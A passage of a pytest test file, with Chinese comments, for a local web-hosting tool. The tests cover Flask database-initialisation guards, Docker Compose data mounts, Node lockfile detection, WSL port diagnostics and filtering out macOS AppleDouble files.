    "(Path(app.instance_path) / 'prod.sqlite').with_name('actual.sqlite')",
    'f"{app.instance_path}/prod.sqlite" + suffix',
])
def test_init_db_does_not_accept_a_path_subexpression(tmp_path: Path, expr: str) -> None:
    _write_factory(tmp_path, expr)
    start, _ = _detect_start(tmp_path)
    assert "init-db" not in start


@pytest.mark.parametrize("override", [
    "app.config['DATABASE'] = os.environ['DATABASE_PATH']",
    "app.config.update(DATABASE=os.environ['DATABASE_PATH'])",
    "app.config.from_mapping(DATABASE=os.path.join(app.instance_path, DB_NAME))",
    "app.config.from_object('settings')",
])
def test_init_db_skipped_for_unproven_configuration_override(
    tmp_path: Path, override: str,
) -> None:
    _write_factory(tmp_path, "os.path.join(app.instance_path, 'prod.sqlite')")
    init = tmp_path / "flaskr" / "__init__.py"
    init.write_text(init.read_text().replace("    return app", f"    {override}\n    return app"))
    start, _ = _detect_start(tmp_path)
    assert "init-db" not in start


@pytest.mark.parametrize("ctor", [
    "Flask(__name__, **{'instance_path': '/data'})",
    "Flask(__name__, **options)",
    "build_app()",
])
def test_init_db_skipped_for_unproven_constructor(tmp_path: Path, ctor: str) -> None:
    _write_factory(tmp_path, "os.path.join(app.instance_path, 'prod.sqlite')", ctor=ctor)
    start, _ = _detect_start(tmp_path)
    assert "init-db" not in start


def test_mutated_factory_default_does_not_hide_config_override(tmp_path: Path) -> None:
    _write_factory(tmp_path, "os.path.join(app.instance_path, 'prod.sqlite')")
    init = tmp_path / "flaskr" / "__init__.py"
    text = init.read_text().replace("def create_app():", "def create_app(test_config=None):")
    text = text.replace("    return app", (
        "    test_config = os.environ\n"
        "    if test_config is not None:\n"
        "        app.config.update(test_config)\n"
        "    return app"
    ))
    init.write_text(text)
    start, _ = _detect_start(tmp_path)
    assert "init-db" not in start


def test_reassigned_app_does_not_use_another_objects_instance_path(tmp_path: Path) -> None:
    _write_factory(tmp_path, "os.path.join(app.instance_path, 'prod.sqlite')")
    init = tmp_path / "flaskr" / "__init__.py"
    init.write_text(init.read_text().replace("    return app", "    app = make_app()\n    return app"))
    start, _ = _detect_start(tmp_path)
    assert "init-db" not in start


def test_optional_instance_config_blocks_init_when_present(tmp_path: Path) -> None:
    project = tmp_path / "project"
    project.mkdir()
    _write_factory(project, "os.path.join(app.instance_path, 'prod.sqlite')")
    init = project / "flaskr" / "__init__.py"
    init.write_text(init.read_text().replace(
        "    return app", "    app.config.from_pyfile('config.py', silent=True)\n    return app",
    ))
    start, _ = _detect_start(project)
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    marker = tmp_path / "init.called"
    _make_stub(bin_dir, "flask", 'touch "$MARKER"\nexit 0\n')
    _make_stub(bin_dir, "gunicorn", "exit 0\n")
    instance = tmp_path / "instance"
    instance.mkdir()
    # config.py 可将 DATABASE 指向任意已有库；存在时不得自动初始化默认路径。
    (instance / "config.py").write_text("DATABASE='/data/existing.sqlite'\n")
    assert _run_guard(start, instance_root=instance, bin_dir=bin_dir, marker=marker) == 0
    assert not marker.exists()
    (instance / "config.py").unlink()
    assert _run_guard(start, instance_root=instance, bin_dir=bin_dir, marker=marker) == 0
    assert marker.exists()


@pytest.mark.parametrize("expr", [
    "os.path.join(app.instance_path, 'prod.sqlite')",
    "os.path.join(app.instance_path, 'db', 'prod.sqlite')",
])
def test_custom_flask_instance_directory_is_persisted(workspace: Workspace, expr: str) -> None:
    _write_factory(workspace.app_current("api"), expr, ctor="Flask(__name__, instance_path='/data')")
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    content = generate_compose(manifest, workspace, host_port=18000).read_text()
    assert "../data/instance:/data" in content
    assert "../data/instance:/app/instance" not in content
    persisted = workspace.app_data("api") / "instance" / "prod.sqlite"
    persisted.write_bytes(b"existing database")
    generate_compose(manifest, workspace, host_port=18000)
    assert persisted.read_bytes() == b"existing database"


def test_constructor_in_separate_entry_keeps_default_instance_mount(workspace: Workspace) -> None:
    """构造在 app.py、SQLite 访问在 db.py 时仍挂载既有 /app/instance。"""
    root = workspace.app_current("api")
    root.mkdir(parents=True, exist_ok=True)
    (root / "app.py").write_text(
        "from flask import Flask\napp = Flask(__name__)\n",
        encoding="utf-8",
    )
    (root / "db.py").write_text(
        "import os\nfrom flask import current_app\n"
        "def db_path():\n"
        "    return os.path.join(current_app.instance_path, 'app.sqlite')\n",
        encoding="utf-8",
    )
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    content = generate_compose(manifest, workspace, host_port=18000).read_text()
    assert "../data/instance:/app/instance" in content


@pytest.mark.parametrize("entry_path, db_path, source_subdir, instance_rel", [
    ("app.py", "storage/db.py", None, "instance"),
    ("service/app.py", "db.py", None, "service/instance"),
    ("vendor/flaskr/__init__.py", "storage/db.py", None, "vendor/instance"),
    ("backend/app.py", "backend/storage/db.py", "backend", "instance"),
])
def test_cross_directory_constructor_controls_instance_mount(
    workspace: Workspace, entry_path: str, db_path: str,
    source_subdir: str | None, instance_rel: str,
) -> None:
    """BUG-941：目录与种子库都属于构造文件，且重建不得覆盖已持久化数据。"""
    root = workspace.app_current("api")
    entry = root / entry_path
    entry.parent.mkdir(parents=True, exist_ok=True)
    entry.write_text("from flask import Flask\napp = Flask(__name__)\n")
    db = root / db_path
    db.parent.mkdir(parents=True, exist_ok=True)
    db.write_text("from flask import current_app\np = current_app.instance_path + '/app.sqlite'\n")
    scan_root = root / source_subdir if source_subdir else root
    seed = scan_root / instance_rel / "app.sqlite"
    seed.parent.mkdir(parents=True)
    seed.write_bytes(b"source database")
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    manifest.sourceSubdir = source_subdir
    content = generate_compose(manifest, workspace, host_port=18000).read_text()
    assert f"../data/instance:/app/{instance_rel}" in content
    persisted = workspace.app_data("api") / "instance" / "app.sqlite"
    assert persisted.read_bytes() == b"source database"
    persisted.write_bytes(b"live database")
    generate_compose(manifest, workspace, host_port=18000)
    assert persisted.read_bytes() == b"live database"


@pytest.mark.parametrize("constructors", [
    {"app.py": "app = Flask(__name__)\nother = Flask(__name__)",
     "helper.py": "helper = Flask(__name__, instance_path='/unused')"},
    {"app.py": "app = Flask(__name__)", "helper.py": "helper = Flask(__name__)"},
    {"db.py": "app = Flask(__name__)",
     "helper.py": "helper = Flask(__name__)\nother = Flask(__name__)"},
    {"db.py": "app = Flask(__name__)", "a.py": "a = Flask(__name__)",
     "b.py": "b = Flask(__name__)"},
    {"app.py": "def create_app():\n    return Flask(__name__)",
     "helper.py": "helper = Flask(__name__, instance_path='/unused')"},
    {"app.py": "from flask import Flask as FlaskApp\napp = FlaskApp(__name__)",
     "helper.py": "helper = Flask(__name__, instance_path='/unused')"},
    {"db.py": "app = Flask(__name__)",
     "helper.py": "from flask.app import Flask as FlaskApp\nother = FlaskApp(__name__)"},
    {"db.py": "from flask import Flask as FlaskApp\n"
     "app = Flask(__name__)\nother = FlaskApp(__name__)"},
])
def test_ambiguous_flask_constructors_do_not_get_a_guessed_mount(
    workspace: Workspace, constructors: dict[str, str],
) -> None:
    """BUG-942：多构造或不可证明的构造不能被忽略后选中无关入口。"""
    root = workspace.app_current("api")
    root.mkdir(parents=True, exist_ok=True)
    for filename, body in constructors.items():
        (root / filename).write_text("from flask import Flask\n" + body + "\n")
    with (root / "db.py").open("a") as stream:
        stream.write("from flask import current_app\np = current_app.instance_path + '/app.sqlite'\n")
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    content = generate_compose(manifest, workspace, host_port=18000).read_text()
    assert "../data/instance:" not in content


def test_unknown_instance_path_does_not_get_a_guessed_mount(workspace: Workspace) -> None:
    _write_factory(workspace.app_current("api"), "os.path.join(app.instance_path, 'prod.sqlite')",
                   ctor="Flask(__name__, instance_path=DATA_DIR)")
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    content = generate_compose(manifest, workspace, host_port=18000).read_text()
    assert "../data/instance:" not in content


def test_explicit_custom_instance_mount_is_preserved(workspace: Workspace, tmp_path: Path) -> None:
    _write_factory(workspace.app_current("api"), "os.path.join(app.instance_path, 'prod.sqlite')",
                   ctor="Flask(__name__, instance_path='/data')")
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    manifest.container.extraVolumes = [f"{tmp_path}/custom:/data"]
    content = generate_compose(manifest, workspace, host_port=18000).read_text()
    assert f"{tmp_path}/custom:/data" in content
    assert "../data/instance:" not in content


def test_custom_instance_inside_managed_data_uses_existing_mount(workspace: Workspace) -> None:
    _write_factory(workspace.app_current("api"), "os.path.join(app.instance_path, 'prod.sqlite')",
                   ctor="Flask(__name__, instance_path='/app/data')")
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    content = generate_compose(manifest, workspace, host_port=18000).read_text()
    assert content.count(":/app/data") == 1
    assert "../data/instance:" not in content


def test_custom_instance_is_rescued_before_rebuild(workspace: Workspace, tmp_path: Path, monkeypatch):
    from local_webpage_access.docker_runtime import DockerRuntime, ComposeResult
    from local_webpage_access.hosting import _rescue_container_data_before_rebuild

    _write_factory(workspace.app_current("api"), "os.path.join(app.instance_path, 'prod.sqlite')",
                   ctor="Flask(__name__, instance_path='/data')")
    manifest = _compose_manifest(has_database=True, database_type="sqlite")
    generate_compose(manifest, workspace, host_port=18000)
    old = tmp_path / "old-instance"
    old.mkdir()
    (old / "prod.sqlite").write_bytes(b"live container database")

    def execute(args, **kwargs):
        assert args[:2] == ["docker", "cp"]
        assert "/data/." in args[2]
        shutil.copytree(old, Path(args[-1]), dirs_exist_ok=True)
        return ComposeResult(args=args, returncode=0)

    runtime = DockerRuntime(workspace)
    monkeypatch.setattr(runtime, "container_id_strict", lambda *a, **k: "old")
    monkeypatch.setattr(runtime, "rescue_container_data", lambda *a, **k: 0)
    monkeypatch.setattr("local_webpage_access.docker_runtime._execute", execute)
    _rescue_container_data_before_rebuild(workspace, manifest, "api", runtime)
    assert (workspace.app_data("api") / "instance" / "prod.sqlite").read_bytes() == b"live container database"


def _make_stub(bin_dir: Path, name: str, body: str) -> None:
    path = bin_dir / name
    path.write_text("#!/bin/sh\n" + body, encoding="utf-8")
    path.chmod(path.stat().st_mode | stat.S_IXUSR | stat.S_IXGRP | stat.S_IXOTH)


def _run_guard(start: str, *, instance_root: Path, bin_dir: Path, marker: Path) -> int:
    """把生成的 sh -c 守卫脚本里的 /app/instance 替换为临时目录后真实执行。"""
    assert start.startswith("sh -c '") and start.endswith("'"), start
    inner = start[len("sh -c '") : -1].replace("/app/instance", str(instance_root))
    env = {**os.environ, "PATH": f"{bin_dir}:{os.environ.get('PATH', '')}", "MARKER": str(marker)}
    return subprocess.run(["sh", "-c", inner], env=env, capture_output=True, text=True).returncode


def test_init_db_guard_executes_only_when_real_database_missing(tmp_path: Path) -> None:
    """复核方的复现：真实 instance/db/prod.sqlite 已存在时不得再调用 init-db。"""
    project = tmp_path / "project"
    project.mkdir()
    _write_factory(project, "os.path.join(app.instance_path, 'db', 'prod.sqlite')")
    start, _notes = _detect_start(project)

    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    marker = tmp_path / "init-db.called"
    _make_stub(bin_dir, "flask", 'echo "$@" > "$MARKER"\nexit 0\n')
    _make_stub(bin_dir, "gunicorn", "exit 0\n")
    instance_root = tmp_path / "instance"
    (instance_root / "db").mkdir(parents=True)
    (instance_root / "db" / "prod.sqlite").write_bytes(b"existing-data")

    assert _run_guard(start, instance_root=instance_root, bin_dir=bin_dir, marker=marker) == 0
    assert not marker.exists(), "库已存在仍执行了 init-db"
    assert (instance_root / "db" / "prod.sqlite").read_bytes() == b"existing-data"

    (instance_root / "db" / "prod.sqlite").unlink()
    assert _run_guard(start, instance_root=instance_root, bin_dir=bin_dir, marker=marker) == 0
    assert marker.exists(), "库不存在时应执行 init-db"
    assert "init-db" in marker.read_text(encoding="utf-8")


# ---- BUG-936：独立子目录的锁文件不被根目录非 workspace 锁覆盖 ----------------


def _write_frontend(root: Path, *, lockfile: str | None) -> Path:
    app = root / "frontend"
    app.mkdir(parents=True)
    (app / "package.json").write_text(
        json.dumps(
            {
                "name": "portfolio",
                "dependencies": {"astro": "^5.0.0"},
                "scripts": {"build": "astro build"},
            }
        ),
        encoding="utf-8",
    )
    if lockfile:
        (app / lockfile).write_text("lockfileVersion: '9.0'\n", encoding="utf-8")
    return app


def _write_tooling_root(root: Path) -> None:
    """根目录只是工具型 package.json（无 workspaces），带自己的 npm 锁。"""
    (root / "package.json").write_text(
        json.dumps({"name": "repo-tooling", "private": True, "devDependencies": {"prettier": "^3"}}),
        encoding="utf-8",
    )
    (root / "package-lock.json").write_text("{}", encoding="utf-8")


def test_independent_frontend_keeps_own_pnpm_lockfile(tmp_path: Path) -> None:
    """根 package-lock.json（无 workspaces）不得把 frontend/pnpm-lock.yaml 改成 npm ci。"""
    _write_tooling_root(tmp_path)
    app = _write_frontend(tmp_path, lockfile="pnpm-lock.yaml")
    tool = inspect_node_toolchain(tmp_path, workdir=app)
    assert tool.manager == "pnpm"
    assert tool.workspace_root.resolve() == app.resolve()
    assert tool.workspaces is False
    candidates = generate_candidates(collect(tmp_path))
    frontend = next(
        c for c in candidates if c.form == "frontend-static" and c.sourceSubdir == "frontend"
    )
    install = frontend.entry.install or ""
    assert "pnpm" in install
    assert "npm ci" not in install


def test_independent_frontend_without_lockfile_falls_back_to_npm_install(tmp_path: Path) -> None:
    """独立 frontend 无锁文件：按自己的目录用 npm install，而不是借根目录的 npm ci。"""
    _write_tooling_root(tmp_path)
    app = _write_frontend(tmp_path, lockfile=None)
    tool = inspect_node_toolchain(tmp_path, workdir=app)
    assert tool.workspace_root.resolve() == app.resolve()
    assert tool.manager == "npm"
    assert tool.install_command == "npm install"


def test_workspace_root_still_wins_over_child_lockfile(tmp_path: Path) -> None:
    """BUG-933 不回归：根声明 workspaces 时，子包残留 npm 锁仍以根 pnpm 为准。"""
    (tmp_path / "pnpm-lock.yaml").write_text("lockfileVersion: '9.0'\n", encoding="utf-8")
    (tmp_path / "pnpm-workspace.yaml").write_text("packages:\n  - frontend\n", encoding="utf-8")
    (tmp_path / "package.json").write_text(
        json.dumps({"private": True, "workspaces": ["frontend"]}), encoding="utf-8"
    )
    app = _write_frontend(tmp_path, lockfile="package-lock.json")
    tool = inspect_node_toolchain(tmp_path, workdir=app)
    assert tool.manager == "pnpm"
    assert tool.workspace_root.resolve() == tmp_path.resolve()


def test_subfolder_without_package_json_uses_root_lockfile(tmp_path: Path) -> None:
    """workdir 只是根项目下的普通子目录（无 package.json）时仍以根为安装根。"""
    (tmp_path / "package.json").write_text(json.dumps({"name": "app"}), encoding="utf-8")
    (tmp_path / "package-lock.json").write_text("{}", encoding="utf-8")
    src = tmp_path / "src"
    src.mkdir()
    tool = inspect_node_toolchain(tmp_path, workdir=src)
    assert tool.workspace_root.resolve() == tmp_path.resolve()
    assert tool.manager == "npm"
    assert tool.install_command == "npm ci"


@pytest.mark.parametrize("declaration", [
    {"workspaces": ["packages/*"]},
    {"workspaces": {"packages": ["packages/*"]}},
    {"workspaces": ["**", "!frontend"]},
])
def test_unrelated_or_excluded_workspace_does_not_own_frontend(
    tmp_path: Path, declaration: dict,
) -> None:
    _write_tooling_root(tmp_path)
    (tmp_path / "package.json").write_text(json.dumps({"private": True, **declaration}))
    app = _write_frontend(tmp_path, lockfile="pnpm-lock.yaml")
    tool = inspect_node_toolchain(tmp_path, workdir=app)
    assert tool.manager == "pnpm"
    assert tool.workspace_root == app.resolve()
    result = Scanner().detect(tmp_path)
    assert result.source_subdir == "frontend"
    assert "pnpm" in (result.entry.install or "")


@pytest.mark.parametrize("patterns, included", [
    (["packages/**"], True),
    (["packages/{group,other}/web"], True),
    (["packages/*"], False),
    (["**", "!packages/group/*"], False),
])
def test_pnpm_workspace_membership_obeys_depth_and_exclusions(
    tmp_path: Path, patterns: list[str], included: bool,
) -> None:
    (tmp_path / "package.json").write_text('{"private":true}')
    (tmp_path / "pnpm-lock.yaml").write_text("lockfileVersion: '9.0'\n")
    (tmp_path / "pnpm-workspace.yaml").write_text(
        "packages:\n" + "".join(f"  - '{pattern}'\n" for pattern in patterns),
    )
    app = tmp_path / "packages" / "group" / "web"
    app.mkdir(parents=True)
    (app / "package.json").write_text('{"name":"web"}')
    (app / "package-lock.json").write_text('{}')
    tool = inspect_node_toolchain(tmp_path, workdir=app)
    assert tool.manager == ("pnpm" if included else "npm")
    assert tool.workspace_root == (tmp_path if included else app).resolve()


# ---- BUG-937：WSL doctor 缺口端口与 guidance 命令同源 ------------------------


@pytest.fixture
def doctor_env(tmp_path: Path):
    root = tmp_path / "ws"
    init_workspace(root)
    ws = Workspace(root)
    config = load_config(ws)
    reg = Registry(ws.db_path)
    reg.open()
    yield ws, config, reg
    reg.close()


def test_expected_port_follows_instance_without_alias() -> None:
    from local_webpage_access.config import Config
    from tests.scripts.test_wsl_network import _yi14_snapshot

    config = Config()
    snap = _yi14_snapshot()
    view = describe_instance_access(snap, host_port=18000, route_host=None, config=config)
    assert view.expected_port == 18000
    aliased = describe_instance_access(snap, host_port=18000, route_host="demo", config=config)
    assert aliased.expected_port == lan_entry_port(config)


def test_wsl_doctor_missing_entry_names_instance_port_without_alias(
    doctor_env, monkeypatch
) -> None:
    """无路径别名、hostPort=18000：标题缺口端口必须是 18000，不能是网关 8080。"""
    from tests.scripts.test_doctor import _seed_static_for_doctor
    from tests.scripts.test_wsl_network import _yi14_snapshot

    ws, config, reg = doctor_env
    _seed_static_for_doctor(ws, reg, "hello", host_port=18000)
    snap = _yi14_snapshot()
    monkeypatch.setattr(
        "local_webpage_access.wsl_network.collect_wsl_network_snapshot", lambda **_k: snap
    )
    result = check_wsl_lan_exposure(ws, config, reg)
    assert result.status == STATUS_WARN
    assert "缺 :18000 转发" in result.message
    gateway_port = lan_entry_port(config)
    if gateway_port and gateway_port != 18000:
        assert f":{gateway_port}" not in result.message
    assert "18000" in (result.suggestion or "")


def test_wsl_doctor_missing_entry_names_gateway_port_with_alias(doctor_env, monkeypatch) -> None:
    """有路径别名时入口是网关端口，标题与建议同为该端口。"""
    from tests.scripts.test_doctor import _seed_static_for_doctor
    from tests.scripts.test_wsl_network import _yi14_snapshot

    ws, config, reg = doctor_env
    _seed_static_for_doctor(ws, reg, "hello", host_port=18000, alias="hello")
    snap = _yi14_snapshot()
    monkeypatch.setattr(
        "local_webpage_access.wsl_network.collect_wsl_network_snapshot", lambda **_k: snap
    )
    result = check_wsl_lan_exposure(ws, config, reg)
    gateway_port = lan_entry_port(config)
    assert gateway_port
    assert f"缺 :{gateway_port} 转发" in result.message


def test_wsl_doctor_does_not_mix_observation_across_instances(doctor_env, monkeypatch) -> None:
    """两个无别名实例各自验证后，不能拿甲的 URL 去对乙的端口。"""
    from local_webpage_access.models import InstanceManifest
    from local_webpage_access.wsl_network import InteropOutputs, build_lan_observation
    from tests.scripts.test_doctor import _seed_static_for_doctor
    from tests.scripts.test_wsl_network import (
        YI14_NETIP,
        YI14_NETROUTE,
        YI14_WSL_VERSION,
        _yi14_snapshot,
    )

    ws, config, reg = doctor_env
    snap = _yi14_snapshot(
        outputs=InteropOutputs(
            wsl_version_text=YI14_WSL_VERSION,
            wslinfo_text="nat\n",
            netip_text=YI14_NETIP,
            netroute_text=YI14_NETROUTE,
            portproxy_text=(
                "0.0.0.0            18000      127.0.0.1         18000\n"
                "0.0.0.0            18001      127.0.0.1         18001\n"
            ),
        )
    )
    for iid, port in (("alpha", 18000), ("beta", 18001)):
        _seed_static_for_doctor(ws, reg, iid, host_port=port)
        path = ws.app_manifest_path(iid)
        manifest = InstanceManifest.load(path)
        manifest.network.externalLanObservation = build_lan_observation(
            snapshot=snap,
            vantage="lan-client",
            protocol="http",
            evidence="page",
            status_code=200,
            url=f"http://10.180.105.74:{port}",
            # BUG-981：观测指纹按各实例入口端口作用域化，写读两侧同口径
            host_port=port,
            config=config,
        ).to_dict()
        manifest.save(path)
        reg.upsert_from_manifest(manifest)
    monkeypatch.setattr(
        "local_webpage_access.wsl_network.collect_wsl_network_snapshot", lambda **_k: snap
    )
    result = check_wsl_lan_exposure(ws, config, reg)
    assert "不匹配" not in result.message
    assert "已记录独立局域网设备验证" in result.message
    assert "exposure=externally-verified" in (result.detail or "")


# ---- merged from test_bug978_flask_metadata.py ----

# macOS 写向非原生文件系统时产生的 AppleDouble 头（\x00\x05\x16\x07），
# 其二进制内容拼入全包文本会让 AST 解析失败、init-db 证明被静默放弃。
_APPLEDOUBLE = b"\x00\x05\x16\x07\x00\x02\x00\x00Mac OS X        \x00" * 8


def test_appledouble_files_do_not_break_init_db_spec(tmp_path: Path) -> None:
    """flaskr 包内混入 ._*.py 二进制元数据时，init-db 包装不得丢失。"""
    _write_factory(tmp_path, "os.path.join(app.instance_path, 'flaskr.sqlite')")
    pkg = tmp_path / "flaskr"
    (pkg / "._db.py").write_bytes(_APPLEDOUBLE)
    (pkg / ".__init__.py").write_bytes(_APPLEDOUBLE)
    spec = _flask_init_db_spec(tmp_path, "flaskr:create_app()")
    assert spec is not None
    init_cmd, db_path, _guards = spec
    assert init_cmd == "flask --app flaskr init-db"
    assert db_path == "/app/instance/flaskr.sqlite"
    start, _notes = _detect_start(tmp_path)
    assert "init-db" in start


def test_hidden_files_excluded_but_package_files_joined(tmp_path: Path) -> None:
    """干净包不受过滤影响：多文件拼接证明照常成立。"""
    _write_factory(tmp_path, "os.path.join(app.instance_path, 'flaskr.sqlite')")
    spec = _flask_init_db_spec(tmp_path, "flaskr:create_app()")
    assert spec is not None


def test_guard_contains_empty_db_probe(tmp_path: Path) -> None:
    """生成守卫须包含 0 字节快路与 sqlite_master 无表探测。"""
    _write_factory(tmp_path, "os.path.join(app.instance_path, 'flaskr.sqlite')")
    start, notes = _detect_start(tmp_path)
    assert "[ ! -s /app/instance/flaskr.sqlite ]" in start
    assert "select count(*) from sqlite_master" in start
    assert any("可证明为空" in note for note in notes)


def _seed_flaskr_data(db_path: Path) -> None:
    """按 flaskr 教程 schema 造「注册用户 + 发布文章」的已有数据。"""
    conn = sqlite3.connect(db_path)
    conn.execute("CREATE TABLE user (id INTEGER PRIMARY KEY, username TEXT UNIQUE)")
    conn.execute("CREATE TABLE post (id INTEGER PRIMARY KEY, author_id INTEGER, title TEXT)")
    conn.execute("INSERT INTO user (username) VALUES ('alice')")
    conn.execute("INSERT INTO post (author_id, title) VALUES (1, '第一篇文章')")
    conn.commit()
    conn.close()


_SEEDER = """import os
import sqlite3

conn = sqlite3.connect(os.environ["DB_PATH"])
conn.execute("CREATE TABLE IF NOT EXISTS user (id INTEGER PRIMARY KEY, username TEXT UNIQUE)")
conn.execute(
    "CREATE TABLE IF NOT EXISTS post (id INTEGER PRIMARY KEY, author_id INTEGER, title TEXT)"
)
conn.execute("INSERT INTO user (username) VALUES ('alice')")
conn.execute("INSERT INTO post (author_id, title) VALUES (1, '第一篇文章')")
conn.commit()
"""


def _flask_stub_records_and_seeds(bin_dir: Path, name: str, seeder: Path) -> None:
    """init-db 存根：记录调用并执行 seeder 按 flaskr schema 建表写数据。"""
    seeder.write_text(_SEEDER, encoding="utf-8")
    script = (
        'echo "$@" >> "$MARKER"\n'
        '"$(command -v python || command -v python3)" "$SEEDER"\n'
        "exit 0\n"
    )
    _make_stub(bin_dir, name, script)


def _run_guard_with_db(
    start: str, *, instance_root: Path, bin_dir: Path, marker: Path, seeder: Path
) -> int:
    db_path = instance_root / "flaskr.sqlite"
    inner = start[len("sh -c '") : -1].replace("/app/instance", str(instance_root))
    env = {
        **os.environ,
        "PATH": f"{bin_dir}:{os.environ.get('PATH', '')}",
        "MARKER": str(marker),
        "DB_PATH": str(db_path),
        "SEEDER": str(seeder),
    }
    return subprocess.run(["sh", "-c", inner], env=env, capture_output=True, text=True).returncode


def test_guard_reinitializes_empty_db_and_preserves_data_across_restarts(
    tmp_path: Path,
) -> None:
    """0 字节空库自愈：init-db 重建表与数据；再次启动（升降级/restart）数据原样保留。"""
    _write_factory(tmp_path, "os.path.join(app.instance_path, 'flaskr.sqlite')")
    start, _notes = _detect_start(tmp_path)

    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    marker = tmp_path / "init-db.called"
    seeder = tmp_path / "seed.py"
    _flask_stub_records_and_seeds(bin_dir, "flask", seeder)
    _make_stub(bin_dir, "gunicorn", "exit 0\n")
    instance_root = tmp_path / "instance"
    instance_root.mkdir()
    db_path = instance_root / "flaskr.sqlite"
    db_path.write_bytes(b"")  # Flask 首次请求 connect 产生的 0 字节空库

    assert _run_guard_with_db(
        start, instance_root=instance_root, bin_dir=bin_dir, marker=marker, seeder=seeder
    ) == 0
    assert marker.exists(), "0 字节空库应允许 init-db 自愈"
    conn = sqlite3.connect(db_path)
    users = conn.execute("SELECT username FROM user").fetchall()
    posts = conn.execute("SELECT title FROM post").fetchall()
    conn.close()
    assert users == [("alice",)]
    assert posts == [("第一篇文章",)]

    # 模拟升降级/重建后再次启动：init-db 不得再执行，注册与文章数据原样保留。
    marker.unlink()
    assert _run_guard_with_db(
        start, instance_root=instance_root, bin_dir=bin_dir, marker=marker, seeder=seeder
    ) == 0
    assert not marker.exists(), "已有数据的真库不得再次 init-db"
    conn = sqlite3.connect(db_path)
    assert conn.execute("SELECT username FROM user").fetchall() == [("alice",)]
    assert conn.execute("SELECT title FROM post").fetchall() == [("第一篇文章",)]
    conn.close()


def test_guard_reinitializes_tabless_sqlite_but_protects_corrupt_file(
    tmp_path: Path,
) -> None:
    """有效但无表的 sqlite（建库中断残留）可重初始化；不可解析文件按真库保护。"""
    _write_factory(tmp_path, "os.path.join(app.instance_path, 'flaskr.sqlite')")
    start, _notes = _detect_start(tmp_path)

    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    marker = tmp_path / "init-db.called"
    _make_stub(bin_dir, "flask", 'echo "$@" >> "$MARKER"\nexit 0\n')
    _make_stub(bin_dir, "gunicorn", "exit 0\n")
    instance_root = tmp_path / "instance"
    instance_root.mkdir()
    db_path = instance_root / "flaskr.sqlite"

    # 有效 sqlite 头但 sqlite_master 为空（建库中断）：允许重初始化。
    conn = sqlite3.connect(db_path)
    conn.execute("PRAGMA user_version = 1")
    conn.close()
    assert db_path.stat().st_size > 0
    assert _run_guard(start, instance_root=instance_root, bin_dir=bin_dir, marker=marker) == 0
    assert marker.exists(), "无表 sqlite 应允许 init-db"
    marker.unlink()

    # 非 sqlite 垃圾内容：无法证明为空，按真库保护。
    db_path.write_bytes(b"not-a-database" * 16)
    assert _run_guard(start, instance_root=instance_root, bin_dir=bin_dir, marker=marker) == 0
    assert not marker.exists(), "不可解析文件不得 init-db"
    assert db_path.read_bytes() == b"not-a-database" * 16


def test_guard_still_skips_when_config_guard_present(tmp_path: Path) -> None:
    """可选 instance 配置文件存在时，即使库缺失也不得 init-db（既有守卫语义）。"""
    _write_factory(tmp_path, "os.path.join(app.instance_path, 'flaskr.sqlite')")
    pkg_init = tmp_path / "flaskr" / "__init__.py"
    pkg_init.write_text(
        pkg_init.read_text(encoding="utf-8").replace(
            "    db.init_app(app)\n",
            "    app.config.from_pyfile('config.py', silent=True)\n    db.init_app(app)\n",
        ),
        encoding="utf-8",
    )
    start, _notes = _detect_start(tmp_path)
    assert "init-db" in start

    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    marker = tmp_path / "init-db.called"
    _make_stub(bin_dir, "flask", 'echo "$@" >> "$MARKER"\nexit 0\n')
    _make_stub(bin_dir, "gunicorn", "exit 0\n")
    instance_root = tmp_path / "instance"
    instance_root.mkdir()
    (instance_root / "config.py").write_text("DATABASE = '/elsewhere/x.sqlite'\n")

    assert _run_guard(start, instance_root=instance_root, bin_dir=bin_dir, marker=marker) == 0
    assert not marker.exists(), "config.py 存在时不得 init-db"


# ---- merged from test_bug991_appledouble_filter.py ----

# 含关键字的 AppleDouble 诱饵：既有元数据二进制头（NUL 字节让 ast.parse 失败），
# 又含 "instance_path" / ".sqlite" 关键字，能命中候选扫描的文本条件。
_APPLEDOUBLE_DECOY = _APPLEDOUBLE + b"\ninstance_path = '/x'\nDB = 'a.sqlite'\n"


# ---- compose：``._*.py`` 不得成为 instance-SQLite 候选 ------------------------


def test_find_instance_sqlite_py_ignores_appledouble_decoy(tmp_path: Path) -> None:
    """``._db.py`` 含关键字且排序靠前时不得抢占 ``min()`` 选中。"""
    (tmp_path / "db.py").write_text(
        "import os\n"
        "from flask import current_app\n"
        "p = os.path.join(current_app.instance_path, 'app.sqlite')\n",
        encoding="utf-8",
    )
    (tmp_path / "._db.py").write_bytes(_APPLEDOUBLE_DECOY)
    assert _find_instance_sqlite_py(tmp_path) == tmp_path / "db.py"


def test_find_instance_sqlite_py_returns_none_for_only_appledouble(tmp_path: Path) -> None:
    """目录里只有 ``._db.py`` 时视为没有候选，而不是选中元数据文件。"""
    (tmp_path / "._db.py").write_bytes(_APPLEDOUBLE_DECOY)
    assert _find_instance_sqlite_py(tmp_path) is None


def test_unique_flask_constructor_ignores_appledouble_py(tmp_path: Path) -> None:
    """``._app.py``（NUL 字节）不得干扰唯一 Flask 构造的证明。"""
    (tmp_path / "app.py").write_text("from flask import Flask\napp = Flask(__name__)\n")
    (tmp_path / "._app.py").write_bytes(_APPLEDOUBLE + b"\napp = Flask(__name__)\n")
    assert _unique_flask_constructor_file(tmp_path) == tmp_path / "app.py"


# ---- compose：instance 持久化挂载不得被 AppleDouble 静默弄丢 -------------------


def test_appledouble_py_does_not_break_instance_mount(workspace: Workspace) -> None:
    """混入 ``._*.py`` 元数据时 ``../data/instance:/app/instance`` 挂载必须保留。

    修复前：``._db.py`` 被 ``_find_instance_sqlite_py`` 选中，其 NUL 内容拼进
    证明文本导致 ``ast.parse`` 失败，挂载证明整体返回 None（静默丢失）。
    """
    root = workspace.app_current("api")
    _write_factory(root, "os.path.join(app.instance_path, 'flaskr.sqlite')")
